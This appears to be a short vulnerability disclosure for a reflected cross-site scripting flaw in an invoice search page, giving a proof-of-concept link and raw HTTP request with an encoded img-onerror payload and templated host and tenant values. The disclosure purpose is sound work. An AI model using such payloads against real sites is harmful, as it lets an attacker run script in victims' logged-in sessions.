# Reflected XSS in invoice search

The search page writes the `q` parameter into the page without encoding.

Open this while signed in:

https://{{DEMO_HOST}}/t/{{TENANT}}/search?q=%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E

Raw request:

```
GET /t/{{TENANT}}/search?q=%3Cimg%20src%3Dx%20onerror%3Dalert(document.domain)%3E HTTP/2
Host: {{DEMO_HOST}}
User-Agent: Mozilla/5.0
```

An alert box with the domain appears. An attacker can send this link to a logged-in accountant and run script in their session.
